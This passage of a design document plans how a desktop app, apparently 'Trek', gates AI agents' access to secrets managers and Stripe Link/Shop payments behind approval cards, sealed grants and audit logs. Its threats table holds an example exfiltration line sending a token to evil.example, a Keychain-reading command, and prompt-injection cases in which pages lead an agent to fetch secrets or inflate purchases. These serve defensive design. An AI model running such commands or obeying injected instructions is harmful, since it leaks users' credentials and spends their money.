     (visible and removable) for `link-cli spend-request*`, `shop checkout complete*` and
     `shop spend-request*`, so an agent running the CLI on its own still meets a card. Those rules
     only see commands; a user who has signed into `link-cli` themselves outside Trek is outside
     this design.

**Link flow:**

1. The agent calls `purchase_request` with the merchant name and URL, the amount, the currency,
   line items, the credential type it wants and its reason. Trek checks its limits and the
   restricted categories it knows of.
2. Trek runs `link-cli spend-request create --no-request-approval`, using its own request id as the
   idempotency key, and reads the request back. The Trek card shows the merchant, the amount and
   the items. The user approves with Touch ID or Face ID.
3. Trek calls `request-approval`. Link pushes to the Link app, and Trek's card says "Approve it in
   Link too", with the approval URL. Trek polls until the request is approved, denied or expired,
   within Link's 30 minutes.
4. Payment:
   - For a Stripe checkout with a Link Pay Token field, Trek fills the token.
   - Otherwise Trek fetches the virtual card to its private file and the agent calls
     `browser_fill_payment` with the checkout's field refs. The fill is refused on any origin other
     than the merchant URL the user approved.
   - The agent submits the order.
5. The outcome goes into the audit log. Trek reports it to Link (`link-cli report`) only with the
   user's yes to sharing it, since it names the domain.

Shared Payment Tokens and MPP (paying an API rather than a web checkout) are left for later: they
need a seller that accepts them, and the same card covers them unchanged.

**Shop flow, in two steps:**

- **Step 1: no partner approval needed.**
  - Trek proxies Shop MCP's read, cart and checkout tools to the agent under a Trek server name:
    search, `create_cart`, `create_checkout`, `update_checkout` and `get_checkout`.
  - When the shopper is ready, Trek reads the checkout itself and shows a card with the merchant,
    the total and the items. "Open checkout" opens `continue_url` in Trek's Browser (or the user's
    own), where the user pays with Shop Pay.
  - Trek never completes the purchase. The user's own click on the merchant's page is the
    approval.
  - `continue_url` and checkout ids are registered as secrets for scrubbing, since they carry a
    key.
- **Step 2: if Shopify approves Trek as a client.**
  - `complete_checkout` goes behind the purchase card. The card lists the offered payment
    instruments for the user to pick (no default, per Shop's rules), then asks for Touch ID or
    Face ID.
  - `create_spend_request` covers stores not on Shopify, with the same card-fill path as Link.
  - Shop sign-in uses Trek's own registered client, so shoppers see "Trek". Trek never poses as
    another client, as with Figma (`connections.rs`).

### Threats and what answers each

| Threat | Answer |
|---|---|
| A page or file the agent reads tells it to fetch `op://Personal/Bank/password` | The card shows the reference and "New for this project". The user's no ends it. Grants are per project and exact by default |
| The agent sends a secret somewhere: `curl evil.example -d $TOKEN` | The card for "Trek runs it" shows the whole command. Fetch and command deny rules hold. Open question: hosts per grant (below) |
| The agent writes itself a grant | Grants are sealed with a Keychain key. A written one counts for nothing |
| A malicious page in the Browser asks for a fill | Fills only go to the origins in the grant, decided by WebKit's origin rather than the page's word |
| The agent inflates or invents a purchase | The card shows the provider's own numbers. Limits are checked first. Each purchase is approved alone, with presence. Any later change asks again |
| A lost or stolen phone | Device-owner auth for grants and purchases. The Mac decides whether phones may grant. Revoke the device in Settings › Phone |
| Values in logs, crash reports or telemetry | Scrubbed by value and by shape. Telemetry carries no text at all (below) |
| The agent reads Trek's Keychain itself: `security find-generic-password -s dev.trek.Trek.shared -w` | Today this works for MCP tokens (see "A gap found on main"). Secrets and provider tokens stay build-tied, where macOS asks first; Phase 0 adds a deny rule; MCP tokens move build-tied once Trek has Developer ID signing (decision 7) |
| A page or agent asks the user to type a card into Trek | There is nowhere in Trek to type one (payment rule 0). Cards are added only in Link's or Shop's own app |
| Malware running as the user | Out of scope, as it is for 1Password's own integration ("accepted risks"). It can read the user's files whatever Trek does |

### Telemetry and privacy

- **Usage counts (opted in) carry:** which connection kinds are set up; uses per kind; approvals
  and denials per kind; and payment counts with outcomes.
- **Never sent:** references, vault, item or project names, merchants, amounts or command lines.
- **docs/PRIVACY.md gains:** a row for `audit/`, and a line saying Delete all Trek data removes
  the audit log, the grants and each connection's tokens. The tokens are Keychain items under
  `dev.trek.Trek`, which the wipe already removes.

### Platforms

- **The same on every platform:** `op`, `bws`, `doppler`, `infisical` and `link-cli`, each a
  release binary Trek pins by SHA-256. `link-cli` has no Intel Mac binary; there it is the npm
  package under Trek's own Node (the parity ledger's "Node.js for npm-only agents"). Shop needs no
  CLI.
- **The Keychain store** uses `trek_core::keychain` everywhere.
- **Presence checks:** Touch ID or the password on a Mac. On Windows, Windows Hello
  (`UserConsentVerifier`), or a typed confirmation where Hello isn't set up. On Linux, the
  password, through polkit where it exists.
- **Browser fills** follow the Browser's own parity, and that is macOS only today: the ledger's
  `browser-passwords` row says WebView2 and WebKitGTK still need their own isolated script world
  and message channel. So `browser_fill_secret` and `browser_fill_payment` are macOS first, and
  aren't offered elsewhere until those exist.
- **Shop** is plain HTTPS from Trek itself (Phase 3), the same everywhere.
- **Each phase gets ledger rows** in `docs/parity/ledger.toml`.

## Phases

| Phase | What | Size |
|---|---|---|
| **0** | The shared-Keychain gap: a built-in deny rule for agent commands reading `dev.trek.Trek*`, the shared store refusing secret and token prefixes, with MCP tokens moving build-tied after Developer ID signing (decision 7) | Small, and worth doing whatever happens to the rest |
| **1** | The reference layer; `keychain://` and `op://` (desktop app and service account); `list_secrets`, `run_with_secrets`, `use_secret`; the card on the Mac and on the phone (`secret_use`, iPhone app included); sealed grants per project; the audit log and its Activity page; scrubbing every tool result in the Direct harness | Large: the base for everything after it |
| **2** | Link: sign-in sheet, limits, `purchase_request`, the purchase card with presence, `browser_fill_payment` (macOS, with processors' frames: decision 8), Link Pay Tokens. Plan: "Phase 2: Link" | Medium |
| **3** | Shop step 1 (HTTP proxy with handles, and the handoff card; no sign-in); `browser_fill_secret` for logins on the vault's fill path (macOS), with `vault://` for imported logins; what's left of `bws://` after Phase 1 (EU servers, state files, labels, install). Plan: "Phase 3" | Medium |
| **4** | `doppler://`, `infisical://`; Shop step 2 once decision 5 changes (`bw://` is already on the Phase 1 branch). Plan: "Phase 4" | Small to medium each |

Phase 1 begins with two spikes, each a day or two, before anything else:

- **How `op` authorizes a process with no `tty`.** Trek runs it from the app, not a terminal. The
  question is what the prompt names, and how long the authorization lasts. If it's poor, the
  fallback is a small helper built on 1Password's Go SDK, whose authorization is per process and
  names that helper.
- **Can `run_with_secrets` hold up under real agents?** That means streaming output, long-running
  commands, and Codex's sandbox (does a command Trek runs belong inside it?).

## Build plans for Phases 2 to 4 (researched 2026-12-10)

Each official CLI was installed into a scratch folder outside the repository, with `HOME` pointed
at an empty folder so nothing touched the user's own configuration. Each was run as far as it goes
without a real payment, a business account or someone else's sign-in, and its current docs were
read. Every command and output below was seen unless it is marked *(docs only)*. No card details
were entered, nothing was bought, and no secret was shown.

| Tool | Version | Where it came from | Run here |
|---|---|---|---|
| `link-cli` | 1.7.1 (2026-12-03) | npm `@stripe/link-cli`; standalone binaries on its GitHub release, each with a `.sha256` | Help, `--llms-full`, `--schema`, signed-out errors, the device sign-in's first step, `--mcp` `tools/list`, its source |
| Shop CLI `shop` | 1.3.0 (UCP 2026-08-25, MCP 2026-07-28); server 1.4.0 | npm `@shopify/shop` (npm's `@shopify/shop-cli` 0.2.0 is not it) | `doctor`, anonymous search, one anonymous checkout create (no order, no payment), `--dry-run`, the device sign-in's first step, raw HTTP `tools/list` |
| `bws` | 2.1.0 | GitHub `bitwarden/sdk-sm` release, SHA-256 checked; signed with Bitwarden's Developer ID (`LTZ2PFU5D6`) | Help, error paths with no token, a malformed token and a well-formed fake one |
| `doppler` | 3.77.1 | GitHub `DopplerHQ/cli` release, SHA-256 checked; ad hoc signature | Help, error paths, its keyring use (from the binary) |
| `infisical` | 0.45.20 (2026-12-09) | GitHub `Infisical/cli` release; the darwin hashes are in `checksums-darwin.txt`, not `cli_*_checksums.txt`; ad hoc signature | Help, error paths with no auth and with bad universal-auth credentials |

Not done, because each needs an account the owner would set up: a signed-in Link session (and a
Link account in the US or Canada for any spend request, test mode included), a Bitwarden machine
account, a Doppler service token, an Infisical machine identity, and a Shop sign-in. The
"Live check" line under each phase says what to run once one exists.

### What the research changes above

1. **Shop step 1 needs no sign-in.** Search, carts and checkouts all ran anonymously, and the
   shopper signs in to Shop on the merchant's own page. So Trek's Shop row has no sign-in in step
   1, and Trek never borrows the Shop CLI's public OAuth client, which Shop's docs keep for
   prototypes ("an app you distribute should use its own registered client"; decision 5 says no
   registration yet).
2. **Trek calls Shop MCP over HTTP itself, with no CLI.** The server is stateless: one `POST
   https://mcp.shop.com/` per call, with no `initialize`. Trek needs no Node and no Shop CLI.
3. **The server has tools its docs don't list:** `get_order`, `ask_business` and
   `submit_feedback`. Trek passes on an allowlist only, so a tool Shop adds later isn't handed
   to agents until Trek has classified it.
4. **Payment fills must reach into a frame.** Stripe's Link Pay Token field
   (`.AiAgentPaymentSteering`) sits in a Stripe iframe, and so do most card forms: Stripe
   Elements (`js.stripe.com`), Shopify's checkout, Adyen and Braintree. The Browser's fill path
   fills the top frame only (`vault.rs`: "never into a frame"). `browser_fill_payment` needs a
   narrow exception: the top page must be at the approved merchant's origin, and the frame must be
   on a short list of payment processors' origins. Decision 8 sets that list (Stripe, Shopify and
   Adyen) and allows it for Link-backed payments only.
5. **The Browser's fills are macOS only.** The parity ledger (`browser-passwords`) says Windows
   and Linux have neither the isolated script world nor the message channel. So
   `browser_fill_secret` and `browser_fill_payment` ship on macOS first; "Platforms" above is
   corrected.
6. **`link-cli --mcp` can't be classified.** It exposes four tools, `search_tools`,
   `get_tool_details`, `call_read_tool` and `call_write_tool`, so a spend request and a balance read
   reach the server through the same `call_write_tool`. That confirms running the CLI behind
   Trek's own tools.
7. **Link's sign-in is a plain JSON file holding a refresh token that rotates.** Trek keeps it in
   the Keychain and writes it to a 0600 file only for the length of one call, one call at a time
   (Phase 2, "Credentials").
8. **`link-cli auth status` prints the first 20 characters of the access token**
   (`tokenPreview`). Trek never shows that output; it reads only `authenticated` and `scope`.
9. **Link may add a buffer on top of the amount.** The README describes `--buffer-amount`
   (experimental, not in 1.7.1's flags): when it's left out, Link may choose a buffer itself, and
   the ceiling is `amount + buffer_amount`. Trek's card shows the ceiling Link reports, not just
   the amount.
10. **Bitwarden is already on the Phase 1 branch.** `bws://` and `bw://` have status, token and
    fetch there (`secrets/providers.rs`, `trek/connections-secrets-phase1`). Phase 3's bws work
    is what's left: EU and self-hosted servers, state files, labels and installing it.
11. **The Doppler CLI keeps its own sign-in in the login Keychain through `/usr/bin/security`**
    (go-keyring), the same gap as "A gap found on main". Trek uses a service token it keeps
    itself and never runs `doppler login`.
12. **Shop checkouts last longer than its docs say:** the one created here expires in 31 days,
    not 6 hours. Trek reads `expires_at` and never assumes.

### Phase 2: Link

#### Commands and what they return

Trek runs each command itself with an argument list (never a shell string), `--format json`, a
clean environment, and `--auth <file>` (see "Credentials").

| Step | Command | What comes back (seen, or *docs only*) |
|---|---|---|
| Is it signed in | `auth status --format json` | `[{"authenticated": false, "credentials_path": "…"}]`, exit 0. Signed in: `authenticated`, `source`, `tokenType`, `scope`, `authorization_details`, and `tokenPreview`, which Trek drops |
| Sign in, step 1 | `auth login --client-name "Trek" --format json` | `{"verification_url": "https://app.link.com/device/setup?code=<words>", "phrase": "<words>", "instruction": …, "_next": {"command": "auth status --interval 5 --max-attempts 60", "poll_interval_seconds": 5}}`. The file now holds `pendingDeviceAuth` (`device_code`, `expires_at`, `interval`, `phrase`, `verification_url`) |
| Sign in, step 2 | `auth status --interval 5 --max-attempts 60 --format json` | Polls until `authenticated: true` *(the approved end: docs only)* |
| Account | `user-info retrieve --format json` | *(docs only)* `agent_wallet_spend_limits.{per_transaction,daily,thirty_day}.{limit,used,remaining}` in cents (`null` means unlimited), `agent_wallet_verification_requirement.{status,action_url}` |
| Payment methods | `payment-methods list --format json` | *(docs only)* `id`, `type`, `card_details.{brand,last4}`, the default flag |
| Create | `spend-request create --no-request-approval --idempotency-key <Trek's purchase id> --amount <minor units> --currency <iso> --merchant-name … --merchant-url … --context <100+ chars> --line-item "name:…,unit_amount:…,quantity:…" --total "type:total,display_text:Total,amount:…" --format json` | *(docs only)* `{"id": "lsrq_…", "status": "created", "amount", "currency", "merchant_name", "merchant_url", "credential_type", "line_items", "totals", "created_at", "expires_at"}`. A repeat with the same key returns the original |
| Read back | `spend-request retrieve <id> --format json` | The same object, which Trek's card shows |
| Ask Link | `spend-request request-approval <id> --format json` | `{"id", "approval_url"}` (the API's `approval_link`, renamed by the CLI) |
| Wait | `spend-request retrieve <id> --interval 2 --max-attempts 900 --timeout 1800 --format json` | Polls until it leaves `created`, `pending_approval` and auto-resuming `requires_action`. Exits non-zero with `POLLING_TIMEOUT` |
| Card | `spend-request retrieve <id> --include card --output-file <private path> --format json` | Writes `{spend_request_id, merchant_name, merchant_url, context, created_at, card}` (0600, `O_EXCL\|O_NOFOLLOW`, refuses an existing file or a symlink). Stdout drops `card` and adds `card_output_file`. `card` holds `number`, `cvc`, `exp_month`, `exp_year`, `billing_address`, `valid_until` |
| Link Pay Token | `spend-request retrieve <id> --include link_pay_token --format json` | The token on stdout: `--output-file` covers cards only. Trek reads it itself; no agent sees that stdout. Valid 30 minutes |
| Next action | `spend-request retrieve <id> --next-action --format json` | `[{"next_action": {type, resolution, display_message, action_url, expires_at}}]` or `[{"next_action": null}]` |
| Cancel | `spend-request cancel <id>` | Revokes the credential |
| Report | `report --domain <host> --outcome success\|blocked\|abandoned --spend-request-id <id> [--tag …]` | Only with the user's yes to sharing (it names the domain) |
| Sign out | `auth logout` | Revokes the refresh token at Link |

**Errors.** `--format json` prints `{"code": "NOT_AUTHENTICATED", "message": …, "cta": …}` and
exits 1. With `--full-output` it prints `{"ok": false, "error": {code, message}, "meta": {command,
duration, cta}}`. A duplicate idempotency key returns `error.duplicate_spend_request` holding the
original request.

**Statuses.** These map onto the purchase card:

| `status` | Card |
|---|---|
| `created` | Trek's own approval (Touch ID) is showing |
| `pending_approval` | "Approve it in Link too", with `approval_url` and the minutes left of Link's 30 |
| `requires_action`, resolution `auto_resume` (`three_d_secure`) | "Your bank wants a check": `action_url`, and keep waiting |
| `requires_action`, any other resolution | The `display_message` verbatim and the `action_url`; this request is finished, and a new one is a new purchase card |
| `approved` | Fetch the credential, then fill |
| `submitted`, `succeeded` | Done, written to the audit log |
| `failed` | `payment_status_details.{code,decline_code}` |
| `denied`, `expired`, `canceled` | Said plainly, nothing retried |

The `next_action` types today are `three_d_secure`, `three_d_secure_retry`,
`select_payment_method`, `update_payment_method`, `re_authorize`, `add_payment_method`,
`ssn_verification`, `identity_verification` and `contact_support`, and 1.7.1's fixtures add
regional ones (`credit_file_match_ca`, `rfc_verification_mx`, `partner_auth_challenge`…). Trek
branches on `resolution` only, as Stripe says.

**Link's own limits** (README, 2026-12-10): $500 a request, $500 a day, $20,000 in 30 days, 30
active requests, 10 approved at once, 50 created an hour, and **200 created in 60 days** (counted
in the USD equivalent). Trek shows them beside its own limits, and counts creations so it can
warn before the 60-day cap.

**What Trek never runs:** `--mcp`, `serve`, `approval-policy`, `--use-approval-policy`,
`--approve` and `--approval-detail` (delegated approval: the app vouches for the user's yes and
Link's own step is skipped), `balances`, `sources`, `transactions`, `insights`, `identity`, `mpp
pay`, `demo`, `onboard`, `--verbose` (it prints response bodies), `--update`, and `--include
card` without `--output-file`.

#### Credentials

- **Where they're kept.** The session (`access_token`, `refresh_token`, `expires_at`, `scope`)
  is kept in the build-tied Keychain as `provider-token:link-session`. The client is link-cli's
  public device client (`lwlpk_…`), named "Trek" in the user's Link app through `--client-name`
  (no posing: decision 5 rules out a registered client).
- **For each call.** Trek writes the session to a new 0600 file in a 0700 folder under its data
  folder, runs the CLI with `--auth <file>`, reads the file back (a refresh rewrites it), saves it
  to the Keychain, and deletes the file. The file exists only while one Trek-run command runs.
- **One call at a time.** Refresh tokens rotate, and two refreshes at once would leave one of the
  two sessions dead. So all Link calls go through one queue (a mutex), including the polls.
- **`LINK_ACCESS_TOKEN` and `LINK_REFRESH_TOKEN` aren't enough on their own.** The CLI then
  refreshes in memory and the rotated refresh token is lost.
- **Environment for each run.** Start empty, then add `PATH`, `HOME` (Trek's private folder) and
  `NO_UPDATE_NOTIFIER=1`. Leave out every `LINK_*` and agent variable (`CLAUDE_CODE_*`, `CODEX_*`),
  which both CLIs read to describe their caller.

#### Installing it

Trek pins link-cli by version and SHA-256, as `trek_core::media_tools` pins ffmpeg:

- **Standalone binaries** from the GitHub release, each with a `.sha256` beside it:
  `link-cli-macos-arm64` (153 MB), `-linux-x64`, `-linux-arm64` and `-win-x64.exe`. They are
  signed ad hoc only, and there is no Intel Mac build. On Windows, run the `.exe` with
  `shell: false`, as the README asks.
- **Intel Macs** get the npm package (`@stripe/link-cli@1.7.1`, integrity `sha512-AbUc5QFp…`, 134
  MB with its dependencies) with `--ignore-scripts`, under Trek's own Node.
- The release's `cli.js` doesn't run alone: it imports chunks that aren't in the release.

#### Trek's side, on Phase 1's base

- **Audit log (`secrets::audit`).** It gains purchase kinds: `PurchaseRequested`,
  `PurchaseApproved` (Trek's card, with presence), `ProviderApproved`, `CredentialIssued`
  (brand and last four only), `Filled`, `Outcome`. `Event` gains `merchant`, `merchant_url`,
  `amount`, `currency`, `provider_request_id`, `card_brand` and `card_last4`, all
  `#[serde(default)]` so Phase 1's lines still read. It uses the same chain and Keychain head.
- **Limits (`trek_core::payments::limits`, new).** Limits per purchase, per day and per 30 days,
  overall and for each project. They're kept in settings and sealed with an HMAC under the grants
  key (`secrets::grants::key`/`seal`), so an agent that edits the file can't raise them. The
  purchase card can't open until limits are set (rule 4).
- **The purchase card (`workspace/purchase.rs`, new, beside `secret_use.rs`).**
  - It shows the merchant name, the merchant's domain on its own line (in punycode when it isn't
    ASCII), the amount and currency, Link's ceiling when there's a buffer, the line items and
    totals read back from `spend-request retrieve`, the payment method's brand and last four, the
    agent's reason, and Trek's and Link's limits with what's used.
  - Its buttons are **Deny** and **Approve with Touch ID** (`trek_passkeys::platform()`, the
    `LAContext` path the vault's fills use). It never offers "for this session".
  - On the phone it is `needs.kind = "purchase"`, and an approval always asks for Face ID or the
    passcode.
- **Tools (`trek-mcp remote trek-link`).** Each is classified like `app_store_connect::classify`:
  - `link_status`: a read. Signed in or not, Link's and Trek's limits, and the payment methods
    with brand and last four only.
  - `purchase_request`: a purchase. Input `{merchant_name, merchant_url, amount, currency,
    line_items, totals, credential: card|link_pay_token, merchant_account_id?, why}`.
  - `purchase_status`: a read. Trek's own state plus Link's status and next action.
  - `browser_fill_payment` `{purchase, fields: {number, exp, cvc, name?, postal?}}`: a fill.
    Refused unless the purchase is `approved` and the top page is at `merchant_url`'s origin
    (`merchant_account_id`'s page, for a Pay Token).
  - `purchase_cancel`: a write, and it asks.
- **The fill (macOS).** A `payments.js` in a content world of its own, injected into frames
  (`forMainFrameOnly: false`), which answers only in:
  - the top frame at the approved origin;
  - a frame whose WebKit origin is on Trek's processor list (Stripe, Shopify, Adyen: decision 8),
    inside that top frame, and only for a credential from an approved Link spend request.

  The values go in as call arguments (as `passwords.rs`'s `fill` does), then are zeroized. Then
  the page is marked filled: `browser_eval` and `browser_screenshot` ask every time, and
  `redact_filled` covers the card number, CVC and expiry. A page an agent has scripted reloads
  first.
- **Default ask rules (decision 4).** While Link is connected:
  `link-cli spend-request*`, `link-cli mpp*`, `link-cli --mcp*` and `link-cli serve*`.
- **Region (decision 6).** The row shows only when the system region is US or CA (`NSLocale`
  `regionCode`, Windows `GetUserDefaultGeoName`, or the `LC_*`/`LANG` territory on Linux), or when
  a Link session is already kept.

#### The Link row in Settings › Connections

| State | Status line | Next step |
|---|---|---|
| Region not US or CA, no session | Row hidden | n/a |
| Not installed | Not installed | Connect (downloads the pinned CLI, then signs in) |
| Not signed in | Not signed in | Sign in… |
| Sign-in under way | Waiting for you in Link (ember) | The sheet: the phrase, "Open Link", Cancel |
| Connected, no limits yet | Connected · email · Set limits first (ember) | Set limits… |
| Connected | Connected · email · Link: $x of $500 today · Trek: $y of $z | Limits… · Activity |
| Link wants a check | Link needs you to verify (ember) | "Open Link" (`agent_wallet_verification_requirement.action_url`) |
| No payment method | No card in Link | "Open Link wallet" (`https://app.link.com/wallet`). Trek has no card form |
| Session kept by another build | Locked | Allow access |
| Refresh failed | Signed out by Link | Sign in again |

The phone gets the same states over `connections`. Sign-in can start from the phone (it shows the
phrase); limits are set on the Mac only.

#### Test fixtures

- **A stand-in `link-cli`.** Phase 1's `TREK_SECRETS_BIN` folder (isolated profile and tests only)
  gains a `link-cli` script, written at run time. It reads its arguments and the `--auth` file and
  prints recorded JSON for each step:
  - signed out (`NOT_AUTHENTICATED`, exit 1);
  - the device step (`verification_url`, `phrase`);
  - `created`, then `pending_approval`, then `approved`;
  - `denied` and `expired`;
  - `requires_action` with `three_d_secure`/`auto_resume` and with `re_authorize`;
  - `failed` with a `decline_code`;
  - a duplicate idempotency key;
  - `POLLING_TIMEOUT`;
  - `--output-file` writing a card file.

  It also rewrites the `--auth` file with a rotated refresh token, so the Keychain round trip is
  tested.
- **Values built at run time.** Card numbers use the test card Link's docs give for `--test`,
  built from parts rather than written whole. Tokens are shaped like Link's (`liwltoken_…`,
  `liwlrefresh_…`) and built at run time, never written in a file (secret scanning flagged a
  literal before).
- **The fixture catalogue.** 1.7.1 carries its own catalogue of `next_action` samples
  (`spend-request simulate --list-scenarios`, which needs a session). Copy the shapes from its
  source (`simulation-scenarios.ts`) into the stand-in.
- **A fuller integration test (optional, Mac).** The real `link-cli` pointed at a local fake
  with `LINK_API_BASE_URL` and `LINK_AUTH_BASE_URL`. The paths it calls are `POST
  {auth}/device/code`, `POST {auth}/device/token`, `GET`/`POST {api}/spend_requests`, `POST
  {api}/spend_requests/{id}/request_approval` and `…/cancel`.
- **A checkout page.** A local page with a top-frame form and a cross-origin iframe holding the
  card fields, proving the fill lands only in the allowed frame and never on another origin.
- **Live check, once there's a Link account in the US or Canada:**
  1. `spend-request create --test …` returns test credentials and charges nothing.
  2. Run the whole card flow against a merchant's test checkout, and confirm what `user-info`
     returns.

#### Open risks

- **Frames (change 4).** Decision 8 allows Stripe's, Shopify's and Adyen's frames, for a
  Link-backed payment only. A checkout whose card fields sit in another processor's frame
  (Braintree, say) can't be filled: the tool says so, and the user pays on the page themselves.
  Each origin on the list is confirmed from a live checkout, with a test page, before it ships.
- **Pay Token checks.** Check for `.AiAgentPaymentSteering` in Trek's own world, not in an agent's
  script: a page can fake the block in the top frame. Trek trusts it only inside a
  `js.stripe.com` frame.
- **The CLI moves fast:** 1.7.0 and 1.7.1 came three days apart, and `--buffer-amount` is in the
  README before the flags. Trek pins a version and tests each update against the stand-in's
  shapes before moving the pin.
- **153 MB** to download for one connection. The Intel Mac route needs Trek's Node.
- **Only US and Canadian customers**, and the cap of 200 requests in 60 days.
- **`user-info`'s field names and the approved sign-in** are from the docs only until there's a
  live session.

### Phase 3: Shop step 1, Bitwarden Secrets Manager, Browser login fills

#### Shop step 1: calls and what they return

Trek's own HTTP client sends one request per tool call, with no session and no sign-in:

```
POST https://mcp.shop.com/
Content-Type: application/json
Accept: application/json, text/event-stream
MCP-Protocol-Version: 2026-07-28
Mcp-Method: tools/call
Mcp-Name: <tool>
{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"<tool>","arguments":{…},
 "_meta":{"io.modelcontextprotocol/protocolVersion":"2026-07-28",
          "io.modelcontextprotocol/clientInfo":{"name":"Trek","version":"<version>"},
          "io.modelcontextprotocol/clientCapabilities":{}}}}
```

A result carries its document in `structuredContent` and the same as JSON text in
`content[0].text`; Trek reads `structuredContent`. Seen:

- **`search_catalog` `{catalog: {query, context: {address_country, currency}, pagination:
  {limit}}}`.** Returns `{ucp: {version}, products: [{id: "gid://shopify/p/…", title, handle,
  description: {plain: <the merchant's HTML>}, media, options, metadata, variants: [{id:
  "gid://shopify/ProductVariant/…", url, price, availability, seller: {id, name, url, domain},
  checkout_url, rating, fulfillment, source}], price_range}], messages, pagination: {has_next_page,
  total_count, cursor}, next: [<advice for agents>]}`. The `seller.domain` (`xxxx.myshopify.com`)
  is what every later call takes as `shop`, not the store's public domain.
- **`create_checkout` `{shop, checkout: {line_items: [{item: {id}, quantity}], context:
  {address_country}}}`.** Anonymous, it came back `status: "incomplete"` with:
  - `id: "gid://shopify/Checkout/…?key=…"`;
  - `continue_url: "https://<shop>/cart/c/…?key=…"`;
  - `currency`;
  - `totals: [{type: "subtotal"|"discount"|"total", amount, display_text}]`, signed minor
    units (a discount is negative);
  - `payment.instruments: []`;
  - `fulfillment.{methods, available_methods}`;
  - `links: [{type: privacy_policy|refund_policy|contact_information|…, title, url}]`;
  - `messages` with `buyer_identity_contact_method_required` and `delivery_address_required`,
    both `severity: "recoverable"`;
  - `expires_at` 31 days out.
- **`tools/list`** returns 23 tools with annotations: 13 reads (`readOnlyHint: true`) and 10
  writes. Without a token, `get_account` and the spend-request tools answer 401 with
  `WWW-Authenticate: Bearer resource_metadata=…, scope="personal_agent"`.
- **Errors.**
  - HTTP 400 carries a JSON-RPC `error` (for example `-32602` and a JSONPath to the field).
  - A tool error is `isError: true`, with `structuredContent.messages` or
    `_meta["com.shopify/error"].{code, retry_after}`.
  - The codes: `rate_limited` (`retry_after` 1 to 3,600 s), `upstream_error`,
    `upstream_rejected`, `upstream_unavailable`, `upstream_input_required`,
    `ambiguous_outcome`, `discovery_failed`, `sign_in_required`.
  - Shop never retries for you. After `ambiguous_outcome`, read with `get_checkout` before
    anything is sent again.
- **Limits.** Requests are capped at 4 MiB, 16,384 JSON values and 64 levels deep. No rate is
  published; Trek obeys `retry_after`.

**What agents get (`trek-mcp remote trek-shop`).**

- **Passed on:** `search_catalog`, `lookup_catalog`, `get_product`, `search_locations`,
  `lookup_locations` and `ask_business` (reads), and `create_cart`, `get_cart`, `update_cart`,
  `create_checkout`, `get_checkout` and `update_checkout` (writes that place no order).
- **Never passed on:** `complete_checkout`, every spend-request and spend-permission tool,
  `get_account`, `search_orders` and `get_order` (these need sign-in), and `submit_feedback`.
- **Unknown tools** are held back until Trek classifies them.
- **Handles, not keys.** A checkout's `id` and `continue_url` carry a key that opens the checkout,
  so agents get a handle (`checkout:3`) in their place and Trek keeps the real values. Carts have
  no key and pass through. This keeps the key out of the model provider's copy, which scrubbing
  after the fact can't reach.
- **The handoff.** One more tool, `checkout_handoff {checkout}`, makes Trek call `get_checkout`
  itself and show the handoff card. The card shows:
  - the merchant's name and `seller.domain`;
  - each line;
  - the totals with their own `display_text`, in the merchant's order;
  - every `messages` entry, with disclosures next to what they're about;
  - every `links` entry;
  - when the status is `ready_for_complete`, the `checkout_summary` markdown verbatim.

  Its button is **Open checkout**, which opens `continue_url` in Trek's Browser, or the user's
  own browser if they choose. The user pays there; Trek places no order.
- **Merchant text is untrusted.** `description.plain` is the merchant's HTML, so Trek passes it on
  marked as page content, as the Browser does with page text.
- **Before an update,** Trek removes `next`, `signals` and `attribution`, as Shop's docs say.

**Shop's row.** Its status lines are Off, Checking…, Ready (no sign-in needed) and Can't reach
Shop (with the HTTP status). Its next steps are a switch (on means agents get `trek-shop`) and
Activity, which lists the checkouts handed off. There's no region gate; Shop picks the currency.

**Fixture.** A local HTTP fake that answers the stateless `POST` with recorded documents:
- a search;
- checkouts in each status (`incomplete`, `requires_escalation`, `ready_for_complete` with a
  `checkout_summary`, `completed`);
- a `rate_limited` error with `retry_after`;
- an `ambiguous_outcome`;
- a 401 for a sign-in tool.

Trek uses it when `TREK_SHOP_MCP_URL` is set, and only in an isolated profile, like
`TREK_SECRETS_BIN`. The tests check:
- handles replace every `?key=`;
- unknown tools are refused;
- the card's totals come from Trek's own `get_checkout`, not from the agent.

**Open risks.**
- The `2026-07-28` protocol is new. If Trek's general MCP client can't speak it, the Shop client
  is its own small module, which is simpler anyway.
- Anonymous checkouts can't use the shopper's saved address, so the shopper fills that in on the
  merchant's page.
- Shopify's agent-commerce terms for unregistered clients aren't published beyond the docs. Read
  them before shipping, as was done for Antigravity.

#### Bitwarden Secrets Manager (`bws://`)

**Built on the Phase 1 branch:**
- the `bws://<uuid>` reference;
- the token in the Keychain as `provider-token:bws-access-token`, checked when saved;
- `bws project list` for status;
- `bws secret get <uuid> --output json --color no` with `BWS_ACCESS_TOKEN` in the environment,
  reading `.value`.

**What's left:**
- **EU and self-hosted servers.** EU users must set the server
  (`https://vault.bitwarden.eu`). Trek keeps a server choice with the token and passes
  `BWS_SERVER_URL`.
- **State files.** By default `bws` keeps encrypted session state in `~/.config/bws/state`, and a
  revoked token keeps working until that session expires. Trek points `BWS_CONFIG_FILE` at a
  config of its own in its data folder. That config either opts out (`state_opt_out = true`) or
  keeps the state folder inside Trek's data folder, which cuts rate-limited logins (Bitwarden
  publishes no numbers, only that many sessions from one IP get limited). Recommended: keep state,
  in Trek's folder, and delete it when the token is removed.
- **`list_secrets` labels.** `bws secret list -o json` returns every value as well as `key`.
  Trek reads `id`, `key`, `projectId` and `note`, drops `value` at once (zeroized), and never
  shows the raw output.
- **Installing it.** Offer the pinned release zip for each platform, from
  `bws-sha256-checksums-<v>.txt`. The macOS build is signed with Bitwarden's Developer ID. There's
  also a `macos-universal` zip.
- **Linking the SDK isn't worth it.** Bitwarden's SDK (`sdk-sm`) is under its own "Bitwarden SDK
  License Agreement", not an open-source licence, so Trek runs the CLI as a separate program.

Seen outputs:
- No token: `Error: 0: Missing access token`, exit 1.
- A token without its key part: `Doesn't contain a decryption key`, exit 1.
- A well-formed unknown token: `Received error message from server: [400 Bad Request]
  {"error":"invalid_client"}`.

Errors come as color-eyre text on stderr, with `Location: crates/bws/src/main.rs:<n>`. Trek shows
only the `0:` line. A token looks like `0.<uuid>.<secret>:<base64 key>`, and a secret's JSON is
`{object: "secret", id, organizationId, projectId, key, value, note, creationDate,
revisionDate}`.

**Row:** Not installed · No token · Locked · Connected · N projects · Bitwarden refused the
token. The next step is Add access token… with a server picker (US, EU, self-hosted URL).

**Fixture:** Phase 1's stand-in `bws` already exists. Add an EU server argument check, and a
